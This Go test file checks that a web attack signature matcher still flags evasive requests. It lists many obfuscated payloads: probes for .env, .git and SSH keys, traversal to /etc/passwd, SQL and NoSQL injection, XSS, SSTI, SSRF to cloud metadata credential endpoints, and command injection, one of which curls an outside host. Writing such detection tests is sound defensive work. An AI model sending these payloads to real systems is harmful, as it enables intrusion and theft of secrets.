package sigs

import (
	"testing"

	"github.com/franciscogfsm/Veyl/engine/internal/sensor"
)

// TestEvasion: attacks rewritten the way scanners and agents dodge signatures (case, encoding,
// comments, alternative syntax, alternative IP forms). Each must still land in an attack family.
func TestEvasion(t *testing.T) {
	cases := []struct {
		path string
		st   int
	}{
		// secrets / source, path tricks (site answers 404 or the guard 403)
		{"/.ENV", 404}, {"/.Env.Local", 404}, {"//.env", 404}, {"/./.env", 404}, {"/static/..%2f.env", 404}, {"/%2eenv", 404}, {"/%252eenv", 404},
		{"/.env;.css", 404}, {"/.env%00.txt", 404}, {"/.env.bak", 404}, {"/.env~", 404}, {"/.env.swp", 404}, {"/.env.save", 404}, {"/.env.dist", 404}, {"/.env.example", 404},
		{"/.git//config", 404}, {"/.git/./HEAD", 404}, {"/.GIT/config", 404}, {"/.git%2fconfig", 404}, {"/.git/logs/HEAD", 404}, {"/.git/index", 404}, {"/.svn/entries", 404}, {"/.hg/hgrc", 404},
		{"/api/../.env", 404}, {"/_next/../.env", 404}, {"/.env/", 404}, {"/.env.", 404}, {"/.env%20", 404}, {"/.env%09", 404}, {"/%2e%65%6e%76", 404}, {"/.%65nv", 404},
		{"/config.json", 404}, {"/secrets.json", 404}, {"/credentials.json", 404}, {"/.vercel/project.json", 404}, {"/vercel.json", 404}, {"/next.config.js", 404}, {"/package.json", 404}, {"/.next/server/pages-manifest.json", 404},
		{"/_next/static/chunks/main.js.map", 404}, {"/server.js.map", 404}, {"/.terraform/terraform.tfstate", 404}, {"/terraform.tfstate", 404}, {"/docker-compose.yml", 404}, {"/.kube/config", 404}, {"/.ssh/id_ed25519", 404},
		// traversal
		{"/api/file?path=....//....//etc/passwd", 200}, {"/api/file?path=..%252f..%252fetc%252fpasswd", 200}, {"/api/file?path=%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd", 200}, {`/api/file?name=..\..\windows\win.ini`, 200},
		{"/api/file?path=/proc/self/environ", 200}, {"/api/file?path=/var/task/.env", 200}, {"/api/file?path=../../../../var/task/.env", 200}, {"/_next/image?url=/../../.env&w=64&q=75", 200},
		{"/api/file?f=..%u2216..%u2216etc%u2216passwd", 200}, {"/api/file?f=%2e%2e%5c%2e%2e%5cwindows%5cwin.ini", 200}, {"/api/file?f=/etc/shadow", 200}, {"/api/file?f=c:/windows/win.ini", 200},
		// SQLi obfuscated
		{"/api/products?id=1/**/UNION/**/SELECT/**/1,2,3", 200}, {"/api/products?id=1%20UnIoN%20SeLeCt%20null--", 200}, {"/api/products?id=1+union+all+select+1,2", 200}, {"/api/products?id=1'||(select%20pg_sleep(5))--", 200},
		{"/api/products?id=1%27%20or%201=1--", 200}, {"/api/products?id=1'%20or%20'x'='x", 200}, {"/api/products?id=1)%20or%20(1=1", 200}, {"/api/products?id=1%20AND%20extractvalue(1,concat(0x7e,version()))", 200},
		{"/api/products?id=1;DROP%20TABLE%20users--", 200}, {"/api/products?id=1%20order%20by%2010--", 200}, {"/api/products?id=1'%20AND%20(SELECT%20*%20FROM%20(SELECT(SLEEP(5)))a)--", 200}, {"/api/products?sort=(CASE%20WHEN%201=1%20THEN%20name%20ELSE%20price%20END)", 200},
		{"/api/products?id=1%0aUNION%0aSELECT%0a1", 200}, {"/api/products?id=-1%20/*!50000UNION*/%20/*!50000SELECT*/%201", 200}, {"/api/products?id=1%20%26%26%201=1", 200}, {"/api/products?id=1'%20and%20updatexml(1,concat(0x7e,user()),1)--", 200},
		// NoSQL
		{"/api/login?username[$ne]=x&password[$ne]=x", 200}, {"/api/users?filter={\"$where\":\"sleep(5000)\"}", 200}, {"/api/users?q[$regex]=.*", 200}, {"/api/users?id[$gt]=", 200},
		// XSS obfuscated
		{"/search?q=%3Csvg/onload=alert(1)%3E", 200}, {"/search?q=%3CsCrIpT%3Ealert(1)%3C/ScRiPt%3E", 200}, {"/search?q=%3Cimg%20src=x%20oNeRrOr=alert`1`%3E", 200}, {"/search?q=%22%3E%3Ciframe%20srcdoc=%22%3Cscript%3Ealert(1)%3C/script%3E%22%3E", 200},
		{"/login?next=javascript:alert(1)", 200}, {"/login?next=JaVaScRiPt%3Aalert(1)", 200}, {"/login?next=java%09script:alert(1)", 200}, {"/login?next=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==", 200},
		{"/search?q=%253Cscript%253Ealert(1)%253C%252Fscript%253E", 200}, {"/search?q=%3Cdetails%20open%20ontoggle=alert(1)%3E", 200}, {"/search?q=%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3E%3Cimg%20src=x%20onerror=alert(1)%3E", 200},
		// open redirect
		{"/login?next=//evil.com", 200}, {"/login?redirect=/%5Cevil.com", 200}, {"/login?next=%2F%2Fevil.com%2F", 200}, {"/api/auth/callback?callbackUrl=https://attacker.oast.fun", 200},
		// SSTI
		{"/search?q={{7*'7'}}", 200}, {"/search?q={{''.__class__.__mro__[1].__subclasses__()}}", 200}, {"/search?q=${7*7}", 200}, {"/search?q=%3C%25%3D%207*7%20%25%3E", 200}, {"/search?q=#{7*7}", 200}, {"/search?q={{constructor.constructor('return process')()}}", 200},
		// SSRF
		{"/api/fetch?url=http://[::ffff:169.254.169.254]/", 200}, {"/api/fetch?url=http://2852039166/latest/meta-data/", 200}, {"/api/fetch?url=http://0xA9FEA9FE/", 200}, {"/api/fetch?url=http://169.254.169.254.nip.io/", 200},
		{"/api/fetch?url=http://127.0.0.1:6379/", 200}, {"/api/fetch?url=http://[::1]/", 200}, {"/_next/image?url=http://169.254.169.254/latest/meta-data/&w=64&q=75", 200},
		{"/_next/image?url=http://localhost/admin&w=64&q=75", 200}, {"/api/fetch?url=http://metadata.google.internal/computeMetadata/v1/", 200}, {"/api/fetch?url=http://100.100.100.200/latest/meta-data/", 200}, {"/api/fetch?url=http://169.254.170.2/v2/credentials", 200},
		// command injection
		{"/api/ping?host=127.0.0.1;id", 200}, {"/api/ping?host=127.0.0.1|whoami", 200}, {"/api/ping?host=$(id)", 200}, {"/api/ping?host=`id`", 200}, {"/api/ping?host=127.0.0.1%0aid", 200}, {"/api/ping?host=x%26%26cat%20/etc/passwd", 200}, {"/api/ping?host=;curl%20http://x.oast.fun", 200}, {"/api/ping?host=127.0.0.1${IFS}id", 200},
		// prototype pollution
		{"/api/settings?__proto__[admin]=true", 200}, {"/api/settings?constructor[prototype][admin]=1", 200}, {"/api/settings?__proto__.isAdmin=1", 200},
		// XXE / LDAP / CRLF / header injection
		{"/search?q=%0d%0aSet-Cookie:%20x=1", 200}, {"/search?q=*)(uid=*))(|(uid=*", 200}, {"/api/x?xml=%3C!DOCTYPE%20x%20[%3C!ENTITY%20xxe%20SYSTEM%20%22file:///etc/passwd%22%3E]%3E", 200},
		// Next.js specific
		{"/__nextjs_original-stack-frame?file=/etc/passwd", 404}, {"/_next/data/../../.env", 404}, {"/_next/webpack-hmr", 404}, {"/__nextjs_source-map?filename=/etc/passwd", 404},
		{"/_next/static/../server/app/page.js", 404}, {"/.next/BUILD_ID", 404}, {"/_next/static/development/_buildManifest.js", 404}, {"/api/graphql?query={__schema{types{name}}}", 200}, {"/api/graphql?query=query%20IntrospectionQuery%20%7B__schema%7BqueryType%7Bname%7D%7D%7D", 200},
		// IDOR / mass assignment / JWT none
		{"/api/users/1/../2", 404}, {"/api/session?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIn0.", 200},
	}
	// Out of reach from a log line, so not asserted: mass assignment (?role=admin) and an absolute
	// redirect (?returnTo=https://evil.com) look exactly like real apps; loopback URLs in ?url= are
	// how developers test OAuth against production. Behaviour around them is what catches these.
	miss := 0
	for _, c := range cases {
		h := Match(sensor.Request{RawPath: c.path, Status: c.st, Method: "GET", UserAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}, "")
		if h.Family == "" || h.Family == "not_found" || h.Family == "auth_failure" {
			miss++
			t.Errorf("evaded: %d %s -> %q", c.st, c.path, h.Family)
		}
	}
	t.Logf("%d of %d evasions caught", len(cases)-miss, len(cases))
}
